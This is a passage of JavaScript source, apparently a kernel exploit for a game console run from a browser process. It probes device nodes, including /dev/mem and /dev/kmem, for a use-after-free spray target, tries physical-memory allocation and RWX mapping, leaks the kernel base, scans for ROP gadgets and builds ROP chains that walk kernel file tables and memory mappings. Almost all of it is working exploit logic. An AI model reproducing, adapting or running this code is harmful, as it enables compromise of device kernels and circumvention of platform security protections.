            STATE.surfLines.push("[vq16] sz=0x" + _vsz.toString(16) + " rv=" + _vr + " e=" + _ve);
            if (_vr === 0) {
              _vq16ok = true;
              // dump raw struct as hex u32s
              const _hx = [];
              for (let _bi = 0; _bi < _vsz; _bi += 4) {
                _hx.push(_vb.dv.getUint32(_bi, true).toString(16).padStart(8,'0'));
              }
              STATE.surfLines.push("[vq16] data: " + _hx.join(' '));
              // also try querying a stack/heap addr (host().p.addr or 0x1000000)
              const _vb2 = alloc(_vsz + 8); wipe(_vb2, _vsz + 8);
              const _vr2 = host().callAddr(_vqsa3, [0x1000000, 0, _vb2.at, _vsz]).i32;
              STATE.surfLines.push("[vq16] heapQ rv=" + _vr2 + " e=" + host().errno());
              if (_vr2 === 0) {
                const _hx2 = [];
                for (let _bi2 = 0; _bi2 < _vsz; _bi2 += 4) {
                  _hx2.push(_vb2.dv.getUint32(_bi2, true).toString(16).padStart(8,'0'));
                }
                STATE.surfLines.push("[vq16] heap: " + _hx2.join(' '));
              }
              break;
            }
          }
          if (!_vq16ok) STATE.surfLines.push("[vq16] all sizes EINVAL");
        } catch(_e547) { STATE.surfLines.push("[vq16] vmq ex: " + _e547.message); } }

        // D) /dev/mem + /dev/kmem — physical/kernel memory devices
        { try {
          const _devlist = ["/dev/mem", "/dev/kmem"];
          for (const _dn of _devlist) {
            const _dc = cstr(_dn);
            const _df = sc(S.open, _dc.at, 0).i32;
            const _de = host().errno();
            STATE.surfLines.push("[dev16] open(" + _dn + ") fd=" + _df + " e=" + _de);
            if (_df >= 0) sc(S.close, _df);
          }
        } catch(_ede) { STATE.surfLines.push("[dev16] dev ex: " + _ede.message); } }

      }
    } catch(e) { say("[direct] ext-scan ex: " + e.message); } }


say("[17c] surf-probes-done -- entering apm-preflight");
  // --- APM pre-flight probe ---
  {
    const cloneFd0 = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
    const cloneFd1 = cloneFd0 < 0 ? sc(S.open, cstr("/dev/dipsw").at, 2).i32 : cloneFd0;
    const cloneOk  = cloneFd1 >= 0;
    if (cloneOk) sc(S.close, cloneFd1);
    // dipsw has no numbered unit nodes; count how many times we can open the base path
    let multiCount = 0;
    const multiTemps2 = [];
    for (let u = 0; u < 4; u++) {
      const fd = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
      if (fd >= 0) { multiCount++; multiTemps2.push(fd); } else break;
    }
    for (let i = 0; i < multiTemps2.length; i++) sc(S.close, multiTemps2[i]);
    // kqueue probe: does dipsw actually support EVFILT_READ?
    let kqOk = false;
    if (cloneOk) {
      const probeFd = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
      if (probeFd >= 0) {
        const probeQ = sc(S.kqueue).i32;
        if (probeQ >= 0) {
          const kev = alloc(32);
          kev.dv.setUint32(0, probeFd >>> 0, true);
          kev.dv.setUint32(4, 0, true);
          kev.dv.setUint16(8, 0xFFFF, true);       // EVFILT_READ
          kev.dv.setUint16(10, 0x0001, true);       // EV_ADD
          kev.dv.setUint32(12, 0, true);
          kev.u8.fill(0, 16, 32);
          const armRv = sc(S.kevent, probeQ, kev.at, 1, 0, 0, 0).i32;
          kqOk = (armRv === 0);
          say("[preflight] dipsw kqueue EVFILT_READ: " + (kqOk ? "ok" : "FAILED rv=" + armRv + " errno=" + host().errno()));
          sc(S.close, probeQ);
        }
        sc(S.close, probeFd);
      }
    }
    // when dipsw kqueue works, use it as the device (14.02 path)
    if (kqOk && !_kqDevice) {
      _kqDevice = "/dev/dipsw";
      say("[preflight] dipsw kqfilter works — selecting as UAF device");
    }

    // if dipsw doesn't support kqueue, run expanded probe
    if (!kqOk) {
      say("[preflight] dipsw has no kqueue support — running expanded probe ...");

      // helper: test a fd against a kqueue filter, returns 0 on success
      const kqTest = function (fd, filt) {
        const tq = sc(S.kqueue).i32;
        if (tq < 0) return -99;
        const te = alloc(32);
        te.dv.setUint32(0, fd >>> 0, true);
        te.dv.setUint32(4, 0, true);
        te.dv.setUint16(8, filt & 0xFFFF, true);  // EVFILT
        te.dv.setUint16(10, 0x0001, true);         // EV_ADD
        te.dv.setUint32(12, 0, true);
        te.u8.fill(0, 16, 32);
        const rv = sc(S.kevent, tq, te.at, 1, 0, 0, 0).i32;
        sc(S.close, tq);
        return rv;
      };

      // --- 1. test pipe ---
      {
        const pbuf = alloc(8);
        const prv = sc(S.pipe, pbuf.at).i32;
        if (prv === 0) {
          const prd = pbuf.dv.getInt32(0, true);
          const pwr = pbuf.dv.getInt32(4, true);
          const rdRv = kqTest(prd, 0xFFFF);   // EVFILT_READ
          const wrRv = kqTest(pwr, 0xFFFE);   // EVFILT_WRITE
          say("[kq-probe] pipe read-end kqueue READ=" + (rdRv === 0 ? "OK" : "FAIL rv=" + rdRv)
              + "  write-end WRITE=" + (wrRv === 0 ? "OK" : "FAIL rv=" + wrRv));
          sc(S.close, prd); sc(S.close, pwr);
        } else {
          say("[kq-probe] pipe() FAILED rv=" + prv + " errno=" + host().errno());
        }
      }

      // --- 2. test socket ---
      {
        const sfd = sc(S.socket, 2, 2, 0).i32;  // AF_INET, SOCK_DGRAM
        if (sfd >= 0) {
          const srdRv = kqTest(sfd, 0xFFFF);
          const swrRv = kqTest(sfd, 0xFFFE);
          say("[kq-probe] socket(UDP) READ=" + (srdRv === 0 ? "OK" : "FAIL rv=" + srdRv)
              + "  WRITE=" + (swrRv === 0 ? "OK" : "FAIL rv=" + swrRv));
          sc(S.close, sfd);
        }
        const tfd = sc(S.socket, 2, 1, 0).i32;  // AF_INET, SOCK_STREAM
        if (tfd >= 0) {
          const trdRv = kqTest(tfd, 0xFFFF);
          const twrRv = kqTest(tfd, 0xFFFE);
          say("[kq-probe] socket(TCP) READ=" + (trdRv === 0 ? "OK" : "FAIL rv=" + trdRv)
              + "  WRITE=" + (twrRv === 0 ? "OK" : "FAIL rv=" + twrRv));
          sc(S.close, tfd);
        }
      }

      // --- 3. test socketpair ---
      {
        const spbuf = alloc(8);
        const sprv = sc(S.socketpair, 1, 1, 0, spbuf.at).i32;  // AF_UNIX, SOCK_STREAM
        if (sprv === 0) {
          const sp0 = spbuf.dv.getInt32(0, true);
          const sp1 = spbuf.dv.getInt32(4, true);
          const sp0r = kqTest(sp0, 0xFFFF);
          const sp0w = kqTest(sp0, 0xFFFE);
          say("[kq-probe] socketpair(UNIX) fd0 READ=" + (sp0r === 0 ? "OK" : "FAIL")
              + " WRITE=" + (sp0w === 0 ? "OK" : "FAIL"));
          sc(S.close, sp0); sc(S.close, sp1);
        } else {
          say("[kq-probe] socketpair() FAILED rv=" + sprv + " errno=" + host().errno());
        }
      }

      // --- 4. expanded device scan with both EVFILT_READ and EVFILT_WRITE ---
      const kqCandidates = [
        // 14.04 cdevsw scan: renamed dipsw successor — top priority
        "/dev/dipsw_dev",
        // original candidates
        "/dev/apm", "/dev/notification0", "/dev/notification1",
        "/dev/random", "/dev/urandom", "/dev/null", "/dev/zero", "/dev/rng",
        "/dev/crypto", "/dev/dce", "/dev/hdmi", "/dev/camera",
        "/dev/dmem0", "/dev/dmem1", "/dev/dmem2", "/dev/gc",
        "/dev/ajm", "/dev/av_control", "/dev/icc_power", "/dev/icc_configuration",
        "/dev/sbl_srv", "/dev/mbus_kmod", "/dev/console", "/dev/tty",
        "/dev/ptmx", "/dev/bpf", "/dev/bpf0",
        "/dev/hmd_cmd", "/dev/hmd_snsr", "/dev/uart_icc",
        "/dev/nvhost-ctrl", "/dev/syscon", "/dev/acpi",
        "/dev/pfskey", "/dev/srtc", "/dev/bluetooth",
        "/dev/notification_server", "/dev/aout0", "/dev/aout1",
        "/dev/mixer0", "/dev/dsp0", "/dev/cd0",
        // cdevsw audit (14.04 kernel — custom kqfilter)
        "/dev/zlib", "/dev/luke", "/dev/bt", "/dev/mbus",
        "/dev/mbus_av", "/dev/ctrlp", "/dev/auditpipe",
        "/dev/evtr", "/dev/mpath", "/dev/cayman",
        // 14.04 cdevsw scan: additional devices with kqfilter confirmed in dump
        "/dev/notification", "/dev/eventlog", "/dev/sdk_eventlog",
        "/dev/icc_thermal", "/dev/icc_indicator", "/dev/icc_fan",
        "/dev/icc_device_power", "/dev/icc_sc_config",
        "/dev/devact", "/dev/gbase", "/dev/dbggc",
        "/dev/pltauth0", "/dev/pltauth1", "/dev/driveauth",
        "/dev/npdrm", "/dev/authmgr", "/dev/vtrm",
        "/dev/idata", "/dev/dngl", "/dev/qafutkn",
        "/dev/lvp_config", "/dev/rnps", "/dev/ctrlp_sync",
        "/dev/sshot", "/dev/pfsctldev", "/dev/gsched_is", "/dev/diag",
        "/dev/uvd", "/dev/vce", "/dev/scanin", "/dev/spk",
        "/dev/lvd", "/dev/bd_sched", "/dev/hid",
        "/dev/pup_update", "/dev/s3da", "/dev/bluetooth_hid",
        "/dev/devstat",
      ];
      let _kqNoOpen = 0, _kqNoFilter = 0;
      for (let ci = 0; ci < kqCandidates.length; ci++) {
        const cpath = kqCandidates[ci];
        const cfd = sc(S.open, cstr(cpath).at, 0).i32;
        const cfd2 = cfd < 0 ? sc(S.open, cstr(cpath).at, 2).i32 : cfd;
        if (cfd2 < 0) { _kqNoOpen++; continue; }
        const rr = kqTest(cfd2, 0xFFFF);  // EVFILT_READ
        const wr = kqTest(cfd2, 0xFFFE);  // EVFILT_WRITE
        const tag = (rr === 0 ? "RD=OK" : "RD=NO") + " " + (wr === 0 ? "WR=OK" : "WR=NO");
        if (rr === 0 || wr === 0) {
          // found one — also test multi-open
          const extras = [];
          for (let mi = 0; mi < 4; mi++) {
            const mfd = sc(S.open, cstr(cpath).at, 0).i32;
            if (mfd >= 0) extras.push(mfd); else break;
          }
          say("[kq-probe] " + cpath + " " + tag + " multi=" + (extras.length + 1) + " *** HIT ***");
          for (let mi = 0; mi < extras.length; mi++) sc(S.close, extras[mi]);
          // store first device with kqfilter + multi-open for use in take()
          if (!_kqDevice && (rr === 0 || wr === 0) && extras.length >= 1) {
            _kqDevice = cpath;
            say("[kq-probe] >>> selected " + cpath + " as UAF device filt=" + (rr === 0 ? "RD" : "WR") + " (kqfilter + multi-open)");
          }
        } else {
          say("[kq-probe] " + cpath + " open=YES kqfail RD=" + rr + " WR=" + wr);
          _kqNoFilter++;
        }
        sc(S.close, cfd2);
      }
      say("[kq-probe] scan done: " + kqCandidates.length + " candidates, " + _kqNoOpen + " open=NO, " + _kqNoFilter + " open+kqfail");
    }

    say("[preflight] dipsw clone=" + (cloneOk ? "ok" : ("REFUSED errno=" + host().errno()))
        + " rdwr=" + (cloneFd0 < 0 && cloneFd1 >= 0 ? "needed" : "not-needed")
        + " multi-open=" + multiCount + "/4"
        + " kqueue=" + (kqOk ? "ok" : "UNSUPPORTED")
        + (_kqDevice ? " alt-device=" + _kqDevice : ""));
    if (!cloneOk) {
      say("[preflight] /dev/dipsw refused -- running device probe to find alternative UAF source");
      // probe candidate clone devices: anything openable here could replace APM
      const probes = [
        "/dev/dipsw",
        "/dev/dipsw_dev",
        "/dev/crypto",
        "/dev/nvhost-ctrl",
        "/dev/gc",
        "/dev/hmd_cmd",
        "/dev/hmd_snsr",
        "/dev/icc_power",
        "/dev/icc_configuration",
        "/dev/uart_icc",
        "/dev/sbl_srv",
        "/dev/dmem0",
        "/dev/dmem1",
        "/dev/dmem2",
        "/dev/null",
        "/dev/zero",
        "/dev/random",
        "/dev/urandom",
        "/dev/console",
        "/dev/dce",
        "/dev/hdmi",
        "/dev/camera",
        "/dev/syscon",
        "/dev/acpi",
        "/dev/pfskey",
        "/dev/rng",
        "/dev/srtc",
        "/dev/notification_server",
        "/dev/bluetooth",
        // cdevsw audit (14.04 custom kqfilter)
        "/dev/zlib", "/dev/luke", "/dev/bt", "/dev/mbus",
        "/dev/mbus_av", "/dev/ctrlp", "/dev/auditpipe",
        "/dev/evtr", "/dev/mpath", "/dev/cayman",
      ];
      const ok = [], refused = [];
      for (let pi = 0; pi < probes.length; pi++) {
        const pfd = sc(S.open, cstr(probes[pi]).at, 0).i32;
        if (pfd >= 0) { ok.push(probes[pi]); sc(S.close, pfd); }
        else { refused.push(probes[pi] + ":e" + host().errno()); }
      }
      say("[devprobe] OPEN:    " + (ok.length ? ok.join("  ") : "(none)"));
      say("[devprobe] REFUSED: " + refused.slice(0, 10).join("  "));
      if (refused.length > 10) say("[devprobe] REFUSED(cont): " + refused.slice(10).join("  "));
      if (!is1404) {
        say("[preflight] /dev/dipsw refused -- cannot continue until alternative spray is wired in");
        return false;
      }
      if (_kqDevice) {
        say("[preflight] 14.04: using device " + _kqDevice + " for UAF (kqfilter confirmed)");
      } else {
        say("[preflight] 14.04: no kqfilter device found (dipsw_dev missing too) — pipe fallback (spray will likely miss)");
      }
    }
  }
  // --- dmem0 probe DISABLED (ioctls sandbox-blocked, mmap EPERM on all PAs) ---
  if (false) { try {
    say("[dmem] probing /dev/dmem0 ioctl+mmap interface ...");
    const _dmFd = sc(S.open, cstr("/dev/dmem0").at, 2).i32;  // O_RDWR
    if (_dmFd < 0) {
      const _dmFd2 = sc(S.open, cstr("/dev/dmem0").at, 0).i32;
      say("[dmem] O_RDWR refused (e=" + host().errno() + ") O_RDONLY fd=" + _dmFd2);
      if (_dmFd2 >= 0) sc(S.close, _dmFd2);
    } else {
      say("[dmem] fd=" + _dmFd);

      // 1. DIRECT_MEMORY_QUERY 0xc010a406 — struct { paddr:i64, flags:i32, _pad:i32 } (16 bytes)
      //    Query info about physical address. Try paddr=0, paddr=0x1000, paddr=0x200000.
      for (let _qpa = 0; _qpa < 3; _qpa++) {
        const _qpas = [0, 0x1000, 0x200000][_qpa];
        const _dmqb = alloc(0x20); wipe(_dmqb, 0x20);
        _dmqb.dv.setUint32(0, _qpas, true); // paddr lo
        const _dmqrv = sc(S.ioctl, _dmFd, 0xc010a406, _dmqb.at).i32;
        const _qe = host().errno();
        say("[dmem] QUERY(0xc010a406) paddr=0x"+_qpas.toString(16)+" rv="+_dmqrv+" e="+_qe);
        if (_dmqrv === 0) {
          const _q0l = _dmqb.dv.getUint32(0,true), _q0h = _dmqb.dv.getUint32(4,true);
          const _q1l = _dmqb.dv.getUint32(8,true), _q1h = _dmqb.dv.getUint32(12,true);
          say("[dmem] query out: [0]=0x"+_q0h.toString(16)+_q0l.toString(16).padStart(8,"0")
              +" [8]=0x"+_q1h.toString(16)+_q1l.toString(16).padStart(8,"0"));
          break;
        }
        if (_qe !== 22) break; // stop if not EINVAL (ENOTTY etc means bad cmd)
      }

      // 2a. Pipe FIONBIO — baseline: does ioctl work at all from WebProcess?
      //     rv=0 => ioctl syscall is live; dmem0 is specifically blocked
      //     rv=-1 e=22 => ioctl syscall itself is globally blocked/dead
n      { const _pp = alloc(16); wipe(_pp, 16);
        const _pprv = sc(S.pipe, _pp.at).i32;  // syscall 42
        if (_pprv === 0) {
          const _pfr = _pp.dv.getInt32(0,true);
          const _fb2 = alloc(4); wipe(_fb2, 4);
          const _p2rv = sc(S.ioctl, _pfr, 0x8004667e, _fb2.at).i32;
          say("[dmem] pipe_FIONBIO rv=" + _p2rv + " e=" + host().errno());
          sc(S.close, _pfr); sc(S.close, _pp.dv.getInt32(4,true));
        } else { say("[dmem] pipe() failed e=" + host().errno()); }
      }
      // 2b. dce FIONBIO — if dce ioctls are reachable when dmem0 is not
      { const _dcFd = sc(S.open, cstr("/dev/dce").at, 0).i32;
        if (_dcFd >= 0) {
          const _fb3 = alloc(4); wipe(_fb3, 4);
          const _dcrv = sc(S.ioctl, _dcFd, 0x8004667e, _fb3.at).i32;
          say("[dmem] dce_FIONBIO rv=" + _dcrv + " e=" + host().errno());
          // also try DIRECT_MEMORY_QUERY on dce just to probe
          const _fb4 = alloc(0x20); wipe(_fb4, 0x20);
          const _dqrv = sc(S.ioctl, _dcFd, 0xc010a406, _fb4.at).i32;
          say("[dmem] dce_QUERY rv=" + _dqrv + " e=" + host().errno());
          sc(S.close, _dcFd);
        } else { say("[dmem] dce open failed e=" + host().errno()); }
      }
      // 2c. dmem0 mmap physAddr scan — mmap returned EPERM(1) not EINVAL(22),
      //     suggesting it's NOT sandbox-blocked; try physical offsets > 0
      //     EPERM = driver rejects that PA (not allocated to us)
      //     valid VA = mapped physical page
      { const _scans = [0, 0x1000, 0x200000, 0x1000000, 0x8000000, 0x40000000];
        for (let _si = 0; _si < _scans.length; _si++) {
          const _soff = _scans[_si];
          const _smm = sc(S.mmap, 0, 0x1000, 1, 1, _dmFd, _soff);
          const _slo = _smm.lo >>> 0, _shi = _smm.hi >>> 0;
          const _se = host().errno();
          say("[dmem] mmap_scan pa=0x"+_soff.toString(16)+" lo=0x"+_slo.toString(16)+" e="+_se);
          if (!(_slo === 0xffffffff && _shi === 0xffffffff)) {
            say("[dmem] *** mmap_scan HIT pa=0x"+_soff.toString(16)+" va=0x"+_shi.toString(16)+_slo.toString(16).padStart(8,"0"));
            // read first 32 bytes and log
            let _rxs = "";
            for (let _ri = 0; _ri < 32; _ri += 4) {
              _rxs += _smm.dv ? "?" : sc.read32(v(_slo,_shi), _ri).toString(16).padStart(8,"0") + " ";
            }
            say("[dmem] data: " + _rxs);
            break; // stop at first success
          }
        }
      }
      // placeholder for original FIONBIO dmem0 test (now known rv=-1 e=22)
      { const _fb = alloc(4); wipe(_fb, 4);
        const _fbrv = sc(S.ioctl, _dmFd, 0x8004667e, _fb.at).i32;
        say("[dmem] dmem_FIONBIO rv=" + _fbrv + " e=" + host().errno()); }

      // 2b. DIRECT_MEMORY_ALLOCATE 0xc028a401 Option A: physAddr output at [0]
      //     [0 ]: physAddr placeholder (output written by kernel on success)
      //     [8 ]: searchStart = 0
      //     [16]: searchEnd   = 0x200000000 (8 GB)
      //     [24]: len         = 2 MB
      //     [32]: memType     (0=WB_ONION 1 2 3=WC_GARLIC)
      let _phLo = 0, _phHi = 0, _dmarv = -1;
      for (let _mt = 0; _mt <= 3; _mt++) {
        const _dmab = alloc(0x40); wipe(_dmab, 0x40);
        // [8] searchStart = 0
        _dmab.dv.setUint32(8,  0, true); _dmab.dv.setUint32(12, 0, true);
        // [16] searchEnd = 0x200000000
        _dmab.dv.setUint32(16, 0, true); _dmab.dv.setUint32(20, 2, true);
        // [24] len = 2 MB
        _dmab.dv.setUint32(24, 0x200000, true); _dmab.dv.setUint32(28, 0, true);
        // [32] memType
        _dmab.dv.setUint32(32, _mt, true);
        const _rv = sc(S.ioctl, _dmFd, 0xc028a401, _dmab.at).i32;
        const _e = host().errno();
        say("[dmem] ALLOC_A memType=" + _mt + " rv=" + _rv + " e=" + _e);
        if (_rv === 0) {
          _dmarv = 0;
          _phLo = _dmab.dv.getUint32(0, true); _phHi = _dmab.dv.getUint32(4, true);
          say("[dmem] phys_A=0x"+_phHi.toString(16)+_phLo.toString(16).padStart(8,"0"));
          break;
        }
      }
      // 2c. Option B: searchStart at [0] overwritten with physAddr on success (+ memType=0)
      if (_dmarv !== 0) {
        for (let _mt = 0; _mt <= 3; _mt++) {
          const _dmab = alloc(0x40); wipe(_dmab, 0x40);
          // [0] searchStart=0 (physAddr written back here on success)
          _dmab.dv.setUint32(0,  0, true); _dmab.dv.setUint32(4,  0, true);
          // [8] searchEnd = 0x200000000
          _dmab.dv.setUint32(8,  0, true); _dmab.dv.setUint32(12, 2, true);
          // [16] len = 2 MB
          _dmab.dv.setUint32(16, 0x200000, true); _dmab.dv.setUint32(20, 0, true);
          // [24] alignment = 2 MB
          _dmab.dv.setUint32(24, 0x200000, true); _dmab.dv.setUint32(28, 0, true);
          // [32] memType
          _dmab.dv.setUint32(32, _mt, true);
          const _rv = sc(S.ioctl, _dmFd, 0xc028a401, _dmab.at).i32;
          const _e = host().errno();
          say("[dmem] ALLOC_B memType=" + _mt + " rv=" + _rv + " e=" + _e);
          if (_rv === 0) {
            _dmarv = 0;
            _phLo = _dmab.dv.getUint32(0, true); _phHi = _dmab.dv.getUint32(4, true);
            say("[dmem] phys_B=0x"+_phHi.toString(16)+_phLo.toString(16).padStart(8,"0"));
            break;
          }
        }
      }
      if (_dmarv === 0) {
        // 3. mmap the allocated physical page
        const _dmmm = sc(S.mmap, 0, 0x200000, 3, 1, _dmFd, v(_phLo, _phHi));
        const _vaLo = _dmmm.lo >>> 0, _vaHi = _dmmm.hi >>> 0;
        say("[dmem] mmap(phys) va=0x"+_vaHi.toString(16)+_vaLo.toString(16).padStart(8,"0")+" e="+host().errno());
        if (!(_vaLo === 0xffffffff && _vaHi === 0xffffffff)) {
          say("[dmem] *** MMAP OK — " + (0x200000>>>10) + " KB physical page at VA");
          const _mpv = sc(S.mprotect, v(_vaLo,_vaHi), 0x200000, 7).i32;
          say("[dmem] mprotect RWX rv=" + _mpv + " e=" + host().errno());
        }
        // release
        const _dmrb = alloc(0x10); wipe(_dmrb, 0x10);
        _dmrb.dv.setUint32(0,_phLo,true); _dmrb.dv.setUint32(4,_phHi,true);
        _dmrb.dv.setUint32(8,0x200000,true);
        sc(S.ioctl, _dmFd, 0xc028a402, _dmrb.at);
      }

      // 4. mmap at physical offset 0 — expect EPERM(1)/ENOMEM(12) if sandbox blocks,
      //    or a VA if physical page 0 is accessible (unexpected on retail)
      const _dm0m = sc(S.mmap, 0, 0x1000, 1, 1, _dmFd, 0);
      say("[dmem] mmap(offset=0,PROT_READ) lo=0x"+(_dm0m.lo>>>0).toString(16)+" e="+host().errno());
      if ((_dm0m.lo>>>0) !== 0xffffffff) {
        let _hx0 = "";
        const _va0 = v(_dm0m.lo>>>0, _dm0m.hi>>>0);
        for (let _bi=0; _bi<16; _bi++) _hx0 += ("0"+(host().p.read1(plus(_va0,_bi))&0xff).toString(16)).slice(-2);
        say("[dmem] phys0_page[0..15]="+_hx0);
      }

      sc(S.close, _dmFd);
      say("[dmem] probe done");
    }
  } catch(e) { say("[dmem] exception: " + e.message); } }

  // --- end APM pre-flight ---

  const shot = shooter(gad);
  const hostPage = plus(libc, HOST.page), hostFree = plus(libc, HOST.free);

  say("[17d] apm-done -- kbase scan starting");
  let kbase = STATE.base;
  if (kbase) {
    say("[1] base " + text(kbase) + ", carried over from this boot");
  } else {
    const win = alloc(TUNE.window + 16);
    wipe(win, TUNE.window + 16);

    const r = shot.take(function (c) {
      c.gad("rcx"); c.num(14); c.gad("shr"); c.gad("shl");
      c.grab(win.at, TUNE.window);
    });

    const at = function (off) { return qAt(win, off); };

    let found = null;
    for (let off = 0; off <= TUNE.window - 0x20; off += 8) {
      const a = at(off);
      if (a.hi === 0xffffffff) {
        const b = at(off + 8), c2 = at(off + 0x10), d = at(off + 0x18);
        if (b.hi === 0xffffffff && c2.hi === 0xffffffff && d.hi === 0xffffffff
            && ((b.low - a.low) >>> 0) === 0x20
            && ((c2.low - a.low) >>> 0) === 0x40
            && ((d.low - a.low) >>> 0) === 0x50) { found = a; break; }
      }
    }

    let voted = null;
    {
      const mark = K.anchor % 0x4000, tally = {};
      for (let off = 0; off <= TUNE.window - 8; off += 8) {
        const a = at(off);
        if (a.hi === 0xffffffff && a.low !== 0xffffffff && a.low % 0x4000 === mark) {
          const b = (a.low - K.anchor) >>> 0;
          if (b % 0x4000 === 0) tally[b] = (tally[b] || 0) + 1;
        }
      }
      let best = null, top = 0, second = 0;
      for (const b in tally) {
        const n = tally[b];
        if (n > top) { second = top; best = Number(b); top = n; }
        else if (n > second) second = n;
      }
      if (best !== null && top > second) voted = v(best + K.anchor, 0xffffffff);
    }

    if (found && voted && !same(found, voted)) {
      say("[1] the two readings disagree: " + text(found) + " against " + text(voted)
          + " -- stopping here");
      return false;
    }
    found = found || voted;
    if (found && ((found.low - K.anchor) >>> 0) % 0x4000 !== 0) {
      const rem = ((found.low - K.anchor) >>> 0) % 0x4000;
      const delta = rem <= 0x2000 ? rem : -(0x4000 - rem);
      const oldA = K.anchor;
      K.anchor += delta;
      say("[1] anchor grid-shifted " + delta + ": 0x" + oldA.toString(16) + " -> 0x" + K.anchor.toString(16));
    }

    say("[1] leak: queue=" + r + " sprays=" + shot.sprayed + " anchor="
        + (found ? text(found) : "missed")
        + ((found && voted && same(found, voted)) ? " (both readings agree)" : ""));
    if (!found) {
      if (r === null && shot.sprayed === 0) {
        say("    no free apm unit left -- why: " + (shot.why || "unknown"));
        say("    if why=clone-refused: /dev/dipsw not available on this fw/boot");
        say("    if why=second/third open refused: dipsw multi-open limit hit (try again)");
      } else {
        say("    the spray did not take");
        STATE.retry = true;
      }
      return false;
    }
    kbase = plus(found, -K.anchor);
    STATE.base = kbase;
    say("    base " + text(kbase));
  }

  {
    const SCAN_WIN = 0x1000;
    const SCAN_PRE = 0x200;
    const scanBuf = alloc(SCAN_WIN + 16);
    wipe(scanBuf, SCAN_WIN + 16);
    const scanRef = alloc(16);
    pokeAt(scanRef, 0, plus(kbase, K.swap_rbp - SCAN_PRE));

    const scanR = shot.take(function (c) {
      c.load_rax(scanRef.at);
      c.grab(scanBuf.at, SCAN_WIN);
    }, 0x400);

    say("[1b] gadget scan: " + (scanR === null ? ("null -- " + shot.why) : ("chain=" + scanR)));

    if (ran(scanR)) {
      const sb = rdbuf(scanBuf.at, SCAN_WIN);
      let hit = -1;
      for (let i = 0; i < SCAN_WIN - 2; i++) {
        if (sb[i] === 0x4E && sb[i + 1] === 0x95 && sb[i + 2] === 0xC3) { hit = i; break; }
      }
      if (hit >= 0) {
        const realRVA = K.swap_rbp - SCAN_PRE + hit;
        const delta = realRVA - K.swap_rbp;
        say("[1b] swap_rbp at scan+" + hit + " rva=0x" + realRVA.toString(16)
            + (delta !== 0 ? (" (shifted " + delta + ")") : " (same)"));
        K.swap_rbp = realRVA;
      } else {
        say("[1b] swap_rbp 4e95c3 not in window -- using original, expect crash");
      }
    } else {
      say("[1b] scan shot missed -- using original K.swap_rbp");
    }
  }

  const kat = function (rva) { return plus(kbase, rva); };

  let probe = -1, node = null;
  for (let i = 0; i < PROBE_NODES.length && probe < 0; i++) {
    probe = sc(S.open, cstr(PROBE_NODES[i]).at, 0).i32;
    if (probe >= 0) node = PROBE_NODES[i];
  }
  if (probe < 0) { say("[2] no device node opened for the probe descriptor"); return false; }

  for (let off = 0; off <= HOST.last - HOST.free - 4; off += 4) {
    if (rd4(plus(hostFree, off)) !== 0) {
      say("[2] the spare room behind libc is occupied -- nothing written");
      return false;
    }
  }
  say("[2] probe fd " + probe + " on " + node + ", " + (HOST.last - HOST.free)
      + " bytes of spare room behind libc");

  let reach = TUNE.entries;
  if (MAPS) {
    for (let i = 0; i < MAPS.length; i++) {
      const a0 = MAPS[i][0], b0 = MAPS[i][1];
      const above = a0.hi < hostPage.hi || (a0.hi === hostPage.hi && a0.low <= hostPage.low);
      const below = hostPage.hi < b0.hi || (hostPage.hi === b0.hi && hostPage.low < b0.low);
      if (above && below) { reach = Math.min(TUNE.entries, i + 2); break; }
    }
  }
  say("[3a] walking " + reach + " of " + TUNE.entries + " entries"
      + (MAPS ? (", " + MAPS.length + " mapped") : ""));

  const note = alloc(128), ftab = alloc(0x100);
  const maps = alloc(TUNE.entries * TUNE.stride + 0x100);
  wipe(note, 128); wipe(ftab, 0x100); wipe(maps, TUNE.entries * TUNE.stride);

  const merged = ((ctx.params && ctx.params.get("shots")) || "3") === "3";

  const walkLoop = function (c) {
    for (let k = 0; k < reach; k++) {
      const src = c.grab(plus(maps.at, k * TUNE.stride), TUNE.stride);
      c.load_rax(c.where(src));
      c.gad("load8");
    }
  };

  const r2 = shot.take(function (c) {
    c.slot(kat(K.swap_rbp));
    c.save_rax(note.at);
    c.slot(kat(K.swap_rbp));
    c.load_rax(note.at);
    c.follow(0);
    c.follow(-0x148);
    c.save_rax(plus(note.at, 8));
    c.gad("load8");
    c.save_rax(plus(note.at, 16));
    c.follow(0x48);
    c.follow(0);
    c.follow(probe * 8);
    c.save_rax(plus(note.at, 40));
    c.gad("load8");
    c.save_rax(plus(note.at, 48));
    c.grab(ftab.at, 0x58);

    if (merged) {
      c.load_rax(plus(note.at, 16));
      c.follow(0x168);
      c.gad("load8");
      walkLoop(c);
    }
  }, merged ? 0x1000 + reach * 0x100 : 0x1000);

  const file = qAt(note, 40), ops = qAt(note, 48);
  say("[3] chain=" + (r2 === null ? ("null -- " + shot.why) : r2) + " file=" + text(file) + " ops=" + text(ops));
  if (!inHeap(file) || !inText(ops)) {
    say("    handles implausible -- nothing written"); STATE.retry = true; return false;
  }

  let sane = 0;
  for (let k = 0; k < 10; k++) if (inText(qAt(ftab, k * 8))) sane++;
  if (sane < 6) { say("    operation table unusable, " + sane + " of 10"); return false; }

  let r2b = -1;
  if (!merged) {
    r2b = shot.take(function (c) {
      c.slot(kat(K.swap_rbp));
      c.save_rax(note.at);
      c.slot(kat(K.swap_rbp));
      c.load_rax(note.at);
      c.follow(0);
      c.follow(-0x148);
      c.gad("load8");
      c.follow(0x168);
      c.gad("load8");
      walkLoop(c);
    }, 0x1000 + reach * 0x100);
    say("[3b] address space walked, chain="
        + (r2b === null ? ("null -- " + shot.why) : r2b));
    if (!ran(r2b)) {
      say("    the chain did not run -- the hole was refilled with a real object");
      STATE.retry = true;
      return false;
    }
  }

  let hit = null, walked = 0;
  for (let k = 0; k < reach; k++) {
    const from = qAt(maps, k * TUNE.stride + 0x20);
    const upto = qAt(maps, k * TUNE.stride + 0x28);
    if (from.low === 0 && from.hi === 0 && upto.low === 0 && upto.hi === 0) break;
    if (upto.hi - from.hi > 0x100) break;
    walked = k + 1;
    const above = from.hi < hostPage.hi || (from.hi === hostPage.hi && from.low <= hostPage.low);
    const below = hostPage.hi < upto.hi || (hostPage.hi === upto.hi && hostPage.low < upto.low);
    if (above && below) { hit = k; break; }
  }
  if (hit === null) { say("[4] no mapping covers the host page, " + walked + " walked"); return false; }
  if (hit === 0) { say("[4] the host page is the first mapping -- cannot address it"); return false; }

  const rights = maps.dv.getUint32(hit * TUNE.stride + 0x5c, true);
